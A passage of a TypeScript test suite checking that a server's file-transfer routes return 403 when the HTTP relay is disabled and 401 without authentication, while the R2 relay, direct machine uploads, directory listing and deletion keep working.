    const app = makeApp('http://localhost', true, { FILE_TRANSFER_HTTP_RELAY_ENABLED: 'false' });

    // Oversized / malformed multipart payload must still return 403 before 413 / formData parsing
    const uploadRes = await app.request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: {
        Authorization: 'Bearer test',
        'content-type': 'multipart/form-data; boundary=broken',
        'content-length': String(FILE_TRANSFER_LIMITS.MAX_FILE_SIZE + 50_000_000),
      },
      body: 'not-valid-multipart',
    });
    expect(uploadRes.status).toBe(403);
    await expect(uploadRes.json()).resolves.toEqual({ error: FILE_TRANSFER_HTTP_RELAY_ERROR.DISABLED });

    const attachmentId = '0123456789abcdef0123456789abcdef.txt';
    const tokenRes = await app.request(`/api/server/srv-1/uploads/${attachmentId}/download-token`, {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
    });
    expect(tokenRes.status).toBe(403);
    await expect(tokenRes.json()).resolves.toEqual({ error: FILE_TRANSFER_HTTP_RELAY_ERROR.DISABLED });

    const downloadRes = await app.request(`/api/server/srv-1/uploads/${attachmentId}/download`, {
      headers: { Authorization: 'Bearer test' },
    });
    expect(downloadRes.status).toBe(403);
    await expect(downloadRes.json()).resolves.toEqual({ error: FILE_TRANSFER_HTTP_RELAY_ERROR.DISABLED });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    // Unauthenticated callers still receive 401 before HTTP relay gate
    const unauthRes = await app.request('/api/server/srv-1/upload', { method: 'POST' });
    expect(unauthRes.status).toBe(401);
  });

  it('keeps R2 relay, daemon direct RPCs, and DELETE cleanup functional when HTTP relay is disabled', async () => {
    const app = makeApp('http://localhost', true, { FILE_TRANSFER_HTTP_RELAY_ENABLED: '0' });
    vi.stubGlobal('fetch', vi.fn(async (input: string | URL | Request, init?: RequestInit) => stagedObjectHead(init, 10)));
    try {
      const attachmentId = '0123456789abcdef0123456789abcdef.txt';
      const directRequest = {
        type: MACHINE_DIRECT_FILE_TRANSFER_MSG.REQUEST,
        requestId: 'r'.repeat(32),
        clientUploadId: 'c'.repeat(32),
        capability: 'A'.repeat(43),
        candidates: [{ host: '192.168.2.145', port: 45678 }],
        originalName: 'report.txt',
        size: 5,
        expiresAt: Date.now() + 10_000,
      };
      sendFileTransferRequestMock
        .mockResolvedValueOnce({
          type: R2_RELAY_MSG.DONE,
          ready: { url: 'https://r2.example/signed-get' },
        })
        .mockResolvedValueOnce({
          type: FILE_TRANSFER_MSG.DELETE_DONE,
          requestId: 'a'.repeat(32),
        })
        .mockResolvedValueOnce({
          type: MACHINE_DIRECT_FILE_TRANSFER_MSG.DONE,
          requestId: directRequest.requestId,
          attachment: {
            id: 'b'.repeat(32), source: 'upload', serverId: '', daemonPath: '/uploads/report.txt',
            originalName: 'report.txt', size: 5, createdAt: new Date().toISOString(), downloadable: true,
          },
        })
        .mockResolvedValueOnce({
          type: FILE_TRANSFER_MSG.DIRECTORY_LIST_DONE,
          requestId: 'a'.repeat(32),
          path: '/tmp',
          resolvedPath: '/tmp',
          entries: [],
        });

      const r2Res = await app.request(`/api/server/srv-1/r2-relay/downloads/${attachmentId}`, {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
      });
      expect(r2Res.status).toBe(200);
      const r2Lines = (await r2Res.text()).trim().split('\n').map((l) => JSON.parse(l) as Record<string, unknown>);
      expect(r2Lines.some((e) => e.phase === R2_RELAY_PHASE.READY)).toBe(true);

      const delRes = await app.request(`/api/server/srv-1/uploads/${attachmentId}`, {
        method: 'DELETE',
        headers: { Authorization: 'Bearer test' },
      });
      expect(delRes.status).toBe(200);

      queryOneMock.mockResolvedValue({
        user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null,
        access_role: 'owner', access_source: 'owner', exec_granted: false,
      });
      const directRes = await app.request('/api/server/controlled-1/machine-direct-upload', {
        method: 'POST',
        headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
        body: JSON.stringify(directRequest),
      });
      expect(directRes.status).toBe(200);

      const listRes = await app.request('/api/server/controlled-1/machine-file-list', {
        method: 'POST',
        headers: { Authorization: 'Bearer test', 'Content-Type': 'application/json' },
        body: JSON.stringify({ path: '/tmp' }),
      });
      expect(listRes.status).toBe(200);
    } finally {
      vi.unstubAllGlobals();
    }
  });
});
